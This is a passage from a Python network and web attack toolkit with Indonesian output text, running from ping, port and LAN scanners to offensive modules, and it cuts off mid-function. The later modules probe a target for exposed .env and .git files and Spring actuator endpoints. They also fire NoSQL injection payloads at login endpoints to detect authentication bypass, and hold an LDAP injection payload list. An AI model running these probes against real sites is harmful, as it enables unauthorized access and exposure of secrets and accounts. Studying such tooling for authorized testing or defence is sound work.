            if "ttl=" in line.lower() or "bytes from" in line.lower():
                print(f"  {C.GREEN}{line}{C.RESET}")
            elif "request timeout" in line.lower() or "unreachable" in line.lower():
                print(f"  {C.RED}{line}{C.RESET}")
            elif "min" in line.lower() or "avg" in line.lower() or "packets" in line.lower():
                print(f"  {C.YELLOW}{line}{C.RESET}")
            else:
                print(f"  {C.DIM}{line}{C.RESET}")
        proc.wait()
    except FileNotFoundError:
        print(f"  {C.RED}[!] ping tidak tersedia{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Traceroute ──
def net_traceroute(host):
    print(f"\n  {C.CYAN}{C.BOLD}[TRACEROUTE] → {host}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    cmd = ["tracert", host] if os.name == "nt" else ["traceroute", "-m", "20", host]
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        for line in proc.stdout:
            line = line.rstrip()
            if not line: continue
            if "ms" in line.lower():
                print(f"  {C.GREEN}{line}{C.RESET}")
            elif "*" in line:
                print(f"  {C.YELLOW}{line}{C.RESET}")
            else:
                print(f"  {C.DIM}{line}{C.RESET}")
        proc.wait()
    except FileNotFoundError:
        # Fallback manual traceroute via socket
        print(f"  {C.DIM}traceroute tidak ada, pakai TTL probe...{C.RESET}\n")
        try:
            import struct
            for ttl in range(1, 21):
                recv_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
                send_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
                send_sock.setsockopt(socket.SOL_IP, socket.IP_TTL, ttl)
                recv_sock.settimeout(2)
                recv_sock.bind(("", 33434))
                send_sock.sendto(b"", (host, 33434))
                t_start = time.time()
                curr_addr = None
                try:
                    _, curr = recv_sock.recvfrom(512)
                    curr_addr = curr[0]
                except socket.timeout:
                    pass
                finally:
                    send_sock.close()
                    recv_sock.close()
                rtt = (time.time() - t_start) * 1000
                if curr_addr:
                    try: name = socket.gethostbyaddr(curr_addr)[0]
                    except: name = curr_addr
                    print(f"  {C.GREEN}{ttl:>2}.{C.RESET} {name} ({curr_addr})  {C.YELLOW}{rtt:.1f}ms{C.RESET}")
                    if curr_addr == socket.gethostbyname(host): break
                else:
                    print(f"  {C.DIM}{ttl:>2}. * * * (timeout){C.RESET}")
        except Exception as e:
            print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Speedtest ──
def net_speedtest():
    print(f"\n  {C.CYAN}{C.BOLD}[SPEEDTEST] Internet Speed Test{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    print(f"  {C.DIM}  Mengukur kecepatan download...{C.RESET}")
    test_urls = [
        ("Cloudflare 10MB", "https://speed.cloudflare.com/__down?bytes=10000000"),
        ("Fast.com 5MB",    "https://api.fast.com/netflix/speedtest?https=true&token=YXNkZmFzZGxmbnNkYWZoYXNk&urlCount=1"),
    ]
    for name, url in test_urls:
        try:
            start = time.time()
            r = SESSION.get(url, stream=True, timeout=20, verify=False)
            total = 0
            for chunk in r.iter_content(65536):
                total += len(chunk)
                elapsed = time.time() - start
                mbps = (total * 8) / (elapsed * 1_000_000)
                sys.stdout.write(f"\r  {C.CYAN}⬇  {name}: {C.BOLD}{mbps:.2f} Mbps{C.RESET}  {C.DIM}({total//1024} KB){C.RESET}  ")
                sys.stdout.flush()
                if total >= 10_000_000: break
            elapsed = time.time() - start
            mbps = (total * 8) / (elapsed * 1_000_000)
            sys.stdout.write("\r\033[K")
            print(f"  {C.GREEN}[✓]{C.RESET} {C.BOLD}{name}{C.RESET}: {C.YELLOW}{mbps:.2f} Mbps{C.RESET}  {C.DIM}({total//1024} KB / {elapsed:.1f}s){C.RESET}")
            break
        except Exception:
            pass

    # Latency test
    print(f"\n  {C.DIM}  Mengukur latency...{C.RESET}")
    targets = [("Cloudflare", "1.1.1.1"), ("Google", "8.8.8.8"), ("OpenDNS", "208.67.222.222")]
    for name, ip in targets:
        try:
            times = []
            for _ in range(4):
                t = time.time()
                s = socket.create_connection((ip, 80), timeout=3)
                s.close()
                times.append((time.time()-t)*1000)
            avg = sum(times)/len(times)
            col = C.GREEN if avg < 50 else (C.YELLOW if avg < 150 else C.RED)
            print(f"  {col}[✓]{C.RESET} {name:<12} {C.DIM}({ip}){C.RESET}  latency: {col}{C.BOLD}{avg:.1f}ms{C.RESET}")
        except Exception:
            print(f"  {C.RED}[✗]{C.RESET} {name:<12} timeout")

# ── My IP Info ──
def net_myip():
    print(f"\n  {C.CYAN}{C.BOLD}[MY IP] Info IP & Koneksi{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    # IP lokal
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
        print(f"  {C.BOLD}  IP Lokal     :{C.RESET} {C.GREEN}{local_ip}{C.RESET}")
    except:
        print(f"  {C.BOLD}  IP Lokal     :{C.RESET} {C.DIM}Tidak tersedia{C.RESET}")
    # IP publik
    for url in ["https://api.ipify.org?format=json", "https://ipinfo.io/json"]:
        try:
            code, size, final, hdrs, body = probe(url, timeout=8)
            if code == 200:
                data = json.loads(body)
                pub_ip = data.get("ip","?")
                print(f"  {C.BOLD}  IP Publik    :{C.RESET} {C.YELLOW}{pub_ip}{C.RESET}")
                if "org" in data:    print(f"  {C.BOLD}  ISP          :{C.RESET} {C.DIM}{data.get('org','?')}{C.RESET}")
                if "city" in data:   print(f"  {C.BOLD}  Lokasi       :{C.RESET} {C.DIM}{data.get('city','?')}, {data.get('country','?')}{C.RESET}")
                if "timezone" in data: print(f"  {C.BOLD}  Timezone     :{C.RESET} {C.DIM}{data.get('timezone','?')}{C.RESET}")
                break
        except: pass
    # Hostname
    try:
        hostname = socket.gethostname()
        print(f"  {C.BOLD}  Hostname     :{C.RESET} {C.DIM}{hostname}{C.RESET}")
    except: pass

# ── DNS Resolver ──
def net_dns_resolve(host):
    print(f"\n  {C.CYAN}{C.BOLD}[DNS RESOLVE] → {host}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    rtypes = ["A","AAAA","MX","NS","TXT","CNAME","SOA"]
    for rtype in rtypes:
        try:
            url = f"https://dns.google/resolve?name={host}&type={rtype}"
            code, size, final, hdrs, body = probe(url, timeout=6)
            if code == 200:
                data = json.loads(body)
                answers = data.get("Answer", [])
                if answers:
                    print(f"\n  {C.YELLOW}{C.BOLD}  [{rtype}]{C.RESET}")
                    for ans in answers:
                        print(f"    {C.GREEN}→{C.RESET} {C.DIM}{ans.get('data','?')}  TTL:{ans.get('TTL','?')}{C.RESET}")
        except: pass

# ── Port Scanner ──
def net_portscan(host, port_range="common"):
    print(f"\n  {C.CYAN}{C.BOLD}[PORT SCAN] → {host}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    if port_range == "common":
        ports = [(p, s) for p, s in COMMON_PORTS]
    else:
        try:
            start_p, end_p = map(int, port_range.split("-"))
            ports = [(p, "") for p in range(start_p, end_p+1)]
        except:
            ports = [(p, s) for p, s in COMMON_PORTS]

    open_ports = []
    lock = threading.Lock()
    q = queue.Queue()
    for port, svc in ports: q.put((port, svc))
    total = len(ports)
    done = [0]

    def worker_port():
        while True:
            try: port, svc = q.get_nowait()
            except queue.Empty: break
            try:
                s = socket.socket()
                s.settimeout(1)
                is_open = s.connect_ex((host, port)) == 0
                s.close()
            except: is_open = False
            with lock:
                done[0] += 1
                pct = int((done[0]/total)*35)
                bar = f"{'█'*pct}{'░'*(35-pct)}"
                if is_open:
                    open_ports.append((port, svc))
                    sys.stdout.write("\r\033[K")
                    print(f"  {C.GREEN}[✓]{C.RESET} {C.BOLD}{port:<6}{C.RESET} {C.GREEN}OPEN{C.RESET}  {C.YELLOW}{svc}{C.RESET}")
                sys.stdout.write(f"\r  {C.CYAN}{spinner.next()}{C.RESET} [{C.CYAN}{bar}{C.RESET}] {done[0]}/{total}")
                sys.stdout.flush()
            q.task_done()

    ths = [threading.Thread(target=worker_port, daemon=True) for _ in range(min(50, total))]
    for t in ths: t.start()
    for t in ths: t.join()
    sys.stdout.write("\r\033[K")
    if open_ports:
        print(f"\n  {C.GREEN}{C.BOLD}  Port Terbuka:{C.RESET}")
        for port, svc in sorted(open_ports):
            print(f"    {C.GREEN}✓{C.RESET} {C.BOLD}{port:<6}{C.RESET} {C.YELLOW}{svc}{C.RESET}")
    else:
        print(f"  {C.DIM}Tidak ada port terbuka.{C.RESET}")
    return open_ports

# ── WiFi Info ──
def net_wifi_info():
    print(f"\n  {C.CYAN}{C.BOLD}[WiFi] Informasi Jaringan WiFi{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    cmds = [
        ("Android/Linux",  ["ip", "addr", "show"]),
        ("WiFi Detail",    ["iw", "dev"]),
        ("ifconfig",       ["ifconfig"]),
        ("netstat",        ["netstat", "-rn"]),
    ]
    showed = False
    for label, cmd in cmds:
        try:
            out = subprocess.check_output(cmd, stderr=subprocess.DEVNULL, text=True, timeout=5)
            if out.strip():
                print(f"\n  {C.YELLOW}{C.BOLD}  [{label}]{C.RESET}")
                for line in out.strip().split("\n")[:30]:
                    if any(kw in line.lower() for kw in ["inet","wifi","wlan","ssid","signal","freq","bssid","ether","gateway","default"]):
                        print(f"  {C.GREEN}  {line.strip()}{C.RESET}")
                    else:
                        print(f"  {C.DIM}  {line.strip()}{C.RESET}")
                showed = True
                break
        except: pass
    if not showed:
        print(f"  {C.DIM}  Tidak bisa akses info WiFi.{C.RESET}")
    # Tambahan: cek gateway
    try:
        gw_out = subprocess.check_output(["ip", "route", "show", "default"], stderr=subprocess.DEVNULL, text=True, timeout=3)
        if gw_out.strip():
            print(f"\n  {C.YELLOW}{C.BOLD}  [Gateway]{C.RESET}")
            print(f"  {C.GREEN}  {gw_out.strip()}{C.RESET}")
    except: pass

# ── Network Interface Info ──
def net_interface_info():
    print(f"\n  {C.CYAN}{C.BOLD}[INTERFACE] Network Interfaces{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    try:
        out = subprocess.check_output(["ip", "addr"], stderr=subprocess.DEVNULL, text=True, timeout=5)
        iface = None
        for line in out.strip().split("\n"):
            if re.match(r'^\d+:', line):
                iface = line.split(":")[1].strip().split("@")[0]
                print(f"\n  {C.YELLOW}{C.BOLD}  {iface}{C.RESET}")
            elif "inet " in line:
                ip = line.strip().split()[1]
                print(f"    {C.GREEN}  IPv4: {ip}{C.RESET}")
            elif "inet6" in line:
                ip = line.strip().split()[1]
                print(f"    {C.BLUE}  IPv6: {ip}{C.RESET}")
            elif "link/ether" in line:
                mac = line.strip().split()[1]
                print(f"    {C.DIM}  MAC : {mac}{C.RESET}")
    except:
        # Fallback
        hostname = socket.gethostname()
        try:
            ips = socket.getaddrinfo(hostname, None)
            seen = set()
            for res in ips:
                ip = res[4][0]
                if ip not in seen:
                    seen.add(ip)
                    print(f"  {C.GREEN}  IP: {ip}{C.RESET}")
        except Exception as e:
            print(f"  {C.RED}[!] {e}{C.RESET}")

# ── Bandwidth Monitor ──
def net_bandwidth_monitor(duration=10):
    print(f"\n  {C.CYAN}{C.BOLD}[BANDWIDTH] Monitor Bandwidth ({duration}s){C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    def get_net_bytes():
        try:
            with open("/proc/net/dev") as f:
                lines = f.readlines()
            rx_total, tx_total = 0, 0
            for line in lines[2:]:
                parts = line.split()
                if len(parts) >= 10:
                    rx_total += int(parts[1])
                    tx_total += int(parts[9])
            return rx_total, tx_total
        except: return None, None

    rx0, tx0 = get_net_bytes()
    if rx0 is None:
        print(f"  {C.DIM}  /proc/net/dev tidak tersedia (Android mungkin perlu root){C.RESET}")
        # Fallback: hitung via koneksi aktif
        print(f"  {C.DIM}  Menampilkan koneksi aktif...{C.RESET}\n")
        try:
            out = subprocess.check_output(["ss", "-tuln"], stderr=subprocess.DEVNULL, text=True, timeout=3)
            lines = out.strip().split("\n")
            print(f"  {C.YELLOW}{C.BOLD}  Koneksi Aktif ({len(lines)-1}):{C.RESET}")
            for line in lines[:20]:
                print(f"  {C.DIM}  {line}{C.RESET}")
        except: pass
        return

    print(f"  {C.DIM}  Memantau selama {duration} detik...{C.RESET}\n")
    for i in range(duration):
        time.sleep(1)
        rx1, tx1 = get_net_bytes()
        if rx1 is None: break
        rx_rate = (rx1 - rx0) / 1024
        tx_rate = (tx1 - tx0) / 1024
        bar_rx = "█" * min(int(rx_rate/10), 30)
        bar_tx = "█" * min(int(tx_rate/10), 30)
        sys.stdout.write(f"\r  {C.GREEN}↓ {rx_rate:7.1f} KB/s {bar_rx:<30}{C.RESET}  {C.YELLOW}↑ {tx_rate:7.1f} KB/s {bar_tx:<30}{C.RESET}")
        sys.stdout.flush()
        rx0, tx0 = rx1, tx1
    sys.stdout.write("\n")
    print(f"\n  {C.DIM}Monitor selesai.{C.RESET}")

# ── HTTP Response Time ──
def net_http_timing(url, count=5):
    print(f"\n  {C.CYAN}{C.BOLD}[HTTP TIMING] Response Time → {url}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    times = []
    for i in range(count):
        try:
            t_start = time.time()
            r = SESSION.get(url, timeout=10, verify=False)
            elapsed_ms = (time.time() - t_start) * 1000
            times.append(elapsed_ms)
            col = C.GREEN if elapsed_ms < 300 else (C.YELLOW if elapsed_ms < 1000 else C.RED)
            print(f"  {col}[{i+1}]{C.RESET} {elapsed_ms:7.1f}ms  HTTP {r.status_code}  {C.DIM}{len(r.content)//1024}KB{C.RESET}")
        except Exception as e:
            print(f"  {C.RED}[{i+1}]{C.RESET} Timeout / Error: {e}")
        time.sleep(0.5)
    if times:
        print(f"\n  {C.CYAN}{'─'*40}{C.RESET}")
        print(f"  {C.BOLD}  Min   : {C.GREEN}{min(times):.1f}ms{C.RESET}")
        print(f"  {C.BOLD}  Max   : {C.RED}{max(times):.1f}ms{C.RESET}")
        print(f"  {C.BOLD}  Avg   : {C.YELLOW}{sum(times)/len(times):.1f}ms{C.RESET}")
        print(f"  {C.BOLD}  Jitter: {C.DIM}{max(times)-min(times):.1f}ms{C.RESET}")

# ── Network Scan (Scan Host Aktif di LAN) ──
def net_lan_scan(subnet=None):
    print(f"\n  {C.CYAN}{C.BOLD}[LAN SCAN] Host Aktif di Jaringan Lokal{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    # Deteksi subnet otomatis
    if not subnet:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            parts = local_ip.split(".")
            subnet = ".".join(parts[:3])
            print(f"  {C.DIM}  Subnet terdeteksi: {subnet}.0/24{C.RESET}\n")
        except:
            subnet = "192.168.1"
            print(f"  {C.DIM}  Menggunakan default: {subnet}.0/24{C.RESET}\n")

    active = []
    lock = threading.Lock()
    q = queue.Queue()
    for i in range(1, 255): q.put(i)
    total = 254
    done = [0]

    def scan_host():
        while True:
            try: i = q.get_nowait()
            except queue.Empty: break
            ip = f"{subnet}.{i}"
            try:
                s = socket.socket()
                s.settimeout(0.5)
                # Coba port 80, 443, 22, 445
                is_up = False
                for port in [80, 443, 22, 445, 8080]:
                    if s.connect_ex((ip, port)) == 0:
                        is_up = True
                        break
                s.close()
            except: is_up = False
            with lock:
                done[0] += 1
                pct = int((done[0]/total)*35)
                bar = f"{'█'*pct}{'░'*(35-pct)}"
                if is_up:
                    active.append(ip)
                    try: hostname = socket.gethostbyaddr(ip)[0]
                    except: hostname = ""
                    sys.stdout.write("\r\033[K")
                    print(f"  {C.GREEN}[UP]{C.RESET} {C.BOLD}{ip:<16}{C.RESET} {C.DIM}{hostname}{C.RESET}")
                sys.stdout.write(f"\r  {C.CYAN}{spinner.next()}{C.RESET} [{C.CYAN}{bar}{C.RESET}] {done[0]}/{total}")
                sys.stdout.flush()
            q.task_done()

    ths = [threading.Thread(target=scan_host, daemon=True) for _ in range(50)]
    for t in ths: t.start()
    try:
        for t in ths: t.join()
    except KeyboardInterrupt:
        print(f"\n  {C.YELLOW}[!] Dihentikan{C.RESET}")
    sys.stdout.write("\r\033[K")
    print(f"\n  {C.GREEN}[✓]{C.RESET} {C.BOLD}{len(active)} host aktif ditemukan{C.RESET}")
    return active

# ── Connection Test ──
def net_conn_test():
    print(f"\n  {C.CYAN}{C.BOLD}[CONN TEST] Cek Koneksi Internet{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    targets = [
        ("Google DNS",     "8.8.8.8",          53),
        ("Cloudflare DNS", "1.1.1.1",          53),
        ("Google HTTP",    "www.google.com",   80),
        ("Google HTTPS",   "www.google.com",  443),
        ("GitHub",         "github.com",      443),
        ("Cloudflare",     "cloudflare.com",  443),
    ]
    all_ok = True
    for name, host, port in targets:
        try:
            t_start = time.time()
            s = socket.create_connection((host, port), timeout=5)
            ms = (time.time() - t_start) * 1000
            s.close()
            col = C.GREEN if ms < 200 else (C.YELLOW if ms < 500 else C.RED)
            print(f"  {C.GREEN}[✓]{C.RESET} {name:<20} {col}{ms:6.1f}ms{C.RESET}")
        except Exception:
            all_ok = False
            print(f"  {C.RED}[✗]{C.RESET} {name:<20} {C.RED}GAGAL{C.RESET}")
    print(f"\n  {'  ' if all_ok else '  '}{C.GREEN if all_ok else C.RED}{C.BOLD}{'Internet: OK ✓' if all_ok else 'Ada masalah koneksi ✗'}{C.RESET}")

# ── Packet Loss Test ──
def net_packet_loss(host, count=20):
    print(f"\n  {C.CYAN}{C.BOLD}[PACKET LOSS] Test → {host}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    sent, received = 0, 0
    times = []
    for i in range(count):
        try:
            t = time.time()
            s = socket.create_connection((host, 80 if host not in ("8.8.8.8","1.1.1.1") else 53), timeout=3)
            ms = (time.time()-t)*1000
            s.close()
            received += 1
            times.append(ms)
            col = C.GREEN if ms < 100 else (C.YELLOW if ms < 300 else C.RED)
            print(f"  {col}[{i+1:>2}]{C.RESET} {ms:6.1f}ms")
        except:
            print(f"  {C.RED}[{i+1:>2}]{C.RESET} {C.RED}LOSS{C.RESET}")
        sent += 1
        time.sleep(0.2)
    loss = ((sent-received)/sent)*100 if sent > 0 else 100
    print(f"\n  {C.CYAN}{'─'*40}{C.RESET}")
    print(f"  {C.BOLD}  Sent     : {C.DIM}{sent}{C.RESET}")
    print(f"  {C.BOLD}  Received : {C.GREEN}{received}{C.RESET}")
    loss_col = C.GREEN if loss == 0 else (C.YELLOW if loss < 10 else C.RED)
    print(f"  {C.BOLD}  Loss     : {loss_col}{loss:.1f}%{C.RESET}")
    if times:
        print(f"  {C.BOLD}  Avg RTT  : {C.YELLOW}{sum(times)/len(times):.1f}ms{C.RESET}")

# ── HTTP Header Inspector ──
def net_header_inspect(url):
    print(f"\n  {C.CYAN}{C.BOLD}[HEADERS] HTTP Response Headers → {url}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    try:
        r = SESSION.get(url, timeout=10, verify=False, allow_redirects=True)
        print(f"  {C.BOLD}  Status  :{C.RESET} {C.GREEN if r.status_code==200 else C.RED}{r.status_code} {r.reason}{C.RESET}")
        print(f"  {C.BOLD}  URL     :{C.RESET} {C.DIM}{r.url[:70]}{C.RESET}")
        print(f"  {C.BOLD}  Size    :{C.RESET} {C.DIM}{len(r.content)//1024} KB{C.RESET}\n")
        print(f"  {C.YELLOW}{C.BOLD}  Response Headers:{C.RESET}")
        for k, v in r.headers.items():
            interesting = any(kw in k.lower() for kw in ["server","content","cache","security","x-","strict","access","set-cookie","location"])
            col = C.GREEN if interesting else C.DIM
            print(f"  {col}  {k:<35}{C.RESET}: {v[:70]}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Subnet Calculator ──
def net_subnet_calc(ip_cidr):
    print(f"\n  {C.CYAN}{C.BOLD}[SUBNET] Kalkulator Subnet → {ip_cidr}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    try:
        import ipaddress
        net = ipaddress.ip_network(ip_cidr, strict=False)
        print(f"  {C.BOLD}  Network     :{C.RESET} {C.CYAN}{net.network_address}{C.RESET}")
        print(f"  {C.BOLD}  Broadcast   :{C.RESET} {C.YELLOW}{net.broadcast_address}{C.RESET}")
        print(f"  {C.BOLD}  Netmask     :{C.RESET} {C.DIM}{net.netmask}{C.RESET}")
        print(f"  {C.BOLD}  Wildcard    :{C.RESET} {C.DIM}{net.hostmask}{C.RESET}")
        print(f"  {C.BOLD}  Prefix      :{C.RESET} {C.DIM}/{net.prefixlen}{C.RESET}")
        print(f"  {C.BOLD}  Total Host  :{C.RESET} {C.GREEN}{net.num_addresses:,}{C.RESET}")
        print(f"  {C.BOLD}  Usable Host :{C.RESET} {C.GREEN}{max(0,net.num_addresses-2):,}{C.RESET}")
        print(f"  {C.BOLD}  IP Version  :{C.RESET} {C.DIM}IPv{net.version}{C.RESET}")
        print(f"  {C.BOLD}  Is Private  :{C.RESET} {C.DIM}{net.is_private}{C.RESET}")
        hosts = list(net.hosts())
        if hosts:
            print(f"  {C.BOLD}  First Host  :{C.RESET} {C.DIM}{hosts[0]}{C.RESET}")
            print(f"  {C.BOLD}  Last Host   :{C.RESET} {C.DIM}{hosts[-1]}{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Format salah. Contoh: 192.168.1.0/24 atau 10.0.0.1/8{C.RESET}")

# ── ARP / MAC Lookup ──
def net_arp_scan():
    print(f"\n  {C.CYAN}{C.BOLD}[ARP] ARP Table & MAC Address{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    cmds = [["arp", "-a"], ["ip", "neigh", "show"]]
    for cmd in cmds:
        try:
            out = subprocess.check_output(cmd, stderr=subprocess.DEVNULL, text=True, timeout=5)
            if out.strip():
                print(f"  {C.YELLOW}{C.BOLD}  ARP Table:{C.RESET}")
                for line in out.strip().split("\n"):
                    if any(c.isdigit() for c in line):
                        # Highlight MAC dan IP
                        ip_match = re.search(r'\d+\.\d+\.\d+\.\d+', line)
                        mac_match = re.search(r'([0-9a-fA-F]{2}[:\-]){5}[0-9a-fA-F]{2}', line)
                        ip_str = f"{C.GREEN}{ip_match.group()}{C.RESET}" if ip_match else ""
                        mac_str = f"{C.YELLOW}{mac_match.group()}{C.RESET}" if mac_match else ""
                        print(f"  {C.DIM}  {line.strip()}{C.RESET}")
                return
        except: pass
    print(f"  {C.DIM}  ARP table tidak tersedia.{C.RESET}")

# ── MAC Vendor Lookup ──
def net_mac_vendor(mac):
    print(f"\n  {C.CYAN}{C.BOLD}[MAC] Vendor Lookup → {mac}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    mac_clean = mac.replace(":","").replace("-","").replace(".","").upper()[:6]
    try:
        url = f"https://api.macvendors.com/{mac}"
        code, size, final, hdrs, body = probe(url, timeout=8)
        if code == 200:
            print(f"  {C.GREEN}[✓]{C.RESET} {C.BOLD}Vendor:{C.RESET} {C.YELLOW}{body.strip()}{C.RESET}")
        else:
            print(f"  {C.DIM}Vendor tidak ditemukan untuk MAC: {mac}{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Network Menu ──
NETWORK_MODES = {
    "1":  ("ping",       "🏓 Ping Host",                  "Ping ke host/IP, cek latensi"),
    "2":  ("traceroute", "🗺  Traceroute",                 "Trace rute paket ke tujuan"),
    "3":  ("speedtest",  "⚡ Speed Test",                  "Test kecepatan download & latency"),
    "4":  ("myip",       "📍 My IP Info",                  "Info IP lokal & publik"),
    "5":  ("dns_res",    "📡 DNS Resolver",               "Resolve semua record DNS"),
    "6":  ("portscan",   "🔌 Port Scanner",               "Scan port host tertentu"),
    "7":  ("wifi",       "📶 WiFi & Interface Info",      "Info interface jaringan aktif"),
    "8":  ("iface",      "🖧  Network Interface",         "Detail semua network interface"),
    "9":  ("bandwidth",  "📊 Bandwidth Monitor",          "Monitor penggunaan bandwidth real-time"),
    "10": ("timing",     "⏱  HTTP Response Timing",       "Ukur response time HTTP/HTTPS"),
    "11": ("lanscan",    "🔍 LAN Host Scanner",           "Scan host aktif di jaringan lokal"),
    "12": ("conntest",   "🌐 Connection Test",            "Cek koneksi ke internet"),
    "13": ("packetloss", "📉 Packet Loss Test",           "Ukur packet loss ke target"),
    "14": ("headers",    "📋 HTTP Header Inspector",      "Lihat semua response header HTTP"),
    "15": ("subnet",     "🧮 Subnet Calculator",          "Hitung info subnet CIDR"),
    "16": ("arp",        "📡 ARP Table Scan",             "Lihat ARP table & MAC address"),
    "17": ("macvendor",  "🏷  MAC Vendor Lookup",         "Cari vendor dari MAC address"),
}


# ═══════════════════════════════════════════════════════════════════
#  TOOLS 50-99 — FUNGSI BARU
# ═══════════════════════════════════════════════════════════════════

# ── Tool 50: Multi-Vuln Quick Scan ──
def run_nuclei_sim(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[QUICK] Multi-Vuln Quick Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    quick_checks = [
        ("/robots.txt",          "Robots.txt"),
        ("/.env",                ".env exposed"),
        ("/.git/HEAD",           ".git exposed"),
        ("/phpinfo.php",         "PHPInfo"),
        ("/wp-login.php",        "WordPress Login"),
        ("/admin",               "Admin Panel"),
        ("/actuator/env",        "Spring Actuator"),
        ("/graphql",             "GraphQL"),
        ("/.well-known/security.txt", "Security.txt"),
        ("/sitemap.xml",         "Sitemap"),
        ("/crossdomain.xml",     "Crossdomain"),
        ("/api/v1/",             "API v1"),
        ("/swagger-ui/",         "Swagger UI"),
        ("/console",             "Debug Console"),
        ("/server-status",       "Apache Status"),
    ]
    found = []
    for path, label in quick_checks:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        col, stat = status_color(code)
        if code and code not in (404, None):
            flag = f"  {C.RED}← INTERESTING!{C.RESET}" if code == 200 else ""
            print(f"  {col}[{code}]{C.RESET} {label:<25} {C.DIM}{url}{C.RESET}{flag}")
            if code == 200:
                found.append((label, url))
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"QUICK: {label}","size":size,"final_url":final,"label":"nuclei_sim"})
    if not found:
        print(f"\n  {C.DIM}Tidak ada temuan menarik.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} temuan menarik!{C.RESET}")

# ── Tool 51: NoSQL Injection ──
NOSQLI_PAYLOADS = [
    ('{"$gt": ""}',          "application/json"),
    ('{"$ne": null}',        "application/json"),
    ('{"$where": "1==1"}',   "application/json"),
    ('{"$regex": ".*"}',     "application/json"),
    ('\'; return true; //',  "application/x-www-form-urlencoded"),
]
NOSQLI_PARAMS = ["?username=", "?user=", "?email=", "?id=", "?search="]

def run_nosqli(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[NoSQLi] NoSQL Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    # GET-based
    for param in NOSQLI_PARAMS:
        for payload, ctype in NOSQLI_PAYLOADS[:3]:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code == 200 and size > 100:
                print(f"  {C.GREEN}[!]{C.RESET} {C.BOLD}NoSQLi potensial{C.RESET} → {url[:65]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"NOSQLI-CANDIDATE","size":size,"final_url":final,"label":"nosqli"})
                break
    # POST-based ke /login, /api/login
    for ep in ["/login", "/api/login", "/api/v1/login", "/auth/login"]:
        url = target.rstrip("/") + ep
        for payload, ctype in NOSQLI_PAYLOADS:
            try:
                data = '{"username":{"$ne":null},"password":{"$ne":null}}'
                r = SESSION.post(url, data=data, headers={"Content-Type":"application/json"}, timeout=timeout, verify=False)
                if r.status_code in (200, 302) and any(kw in r.text.lower() for kw in ["token","dashboard","success","welcome"]):
                    print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}NoSQLi AUTH BYPASS!{C.RESET} → {url}")
                    found.append(url)
                    with results_lock:
                        results.append({"url":url,"code":r.status_code,"status":"NOSQLI-AUTH-BYPASS","size":len(r.content),"final_url":url,"label":"nosqli"})
                    break
            except Exception:
                pass
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi NoSQLi.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} potensi NoSQLi!{C.RESET}")

# ── Tool 52: LDAP Injection ──
LDAP_PAYLOADS = ["*", "*)(uid=*))(|(uid=*", "admin)(&)", "*()|%26'", "admin)(!(&(|", "*))%00"]
LDAP_PARAMS = ["?user=", "?username=", "?name=", "?search=", "?q=", "?cn="]

def run_ldapi(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[LDAP] LDAP Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    ldap_errors = ["ldap_","supplied argument is not a valid ldap","invalid dn syntax","ldap error"]
    for param in LDAP_PARAMS:
        for payload in LDAP_PAYLOADS:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if any(e in body.lower() for e in ldap_errors):
                print(f"  {C.CYAN}[!]{C.RESET} {C.BOLD}LDAP ERROR exposed{C.RESET} → {url[:65]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"LDAP-ERROR","size":size,"final_url":final,"label":"ldapi"})
                break
            elif code == 200 and payload == "*" and size > 500:
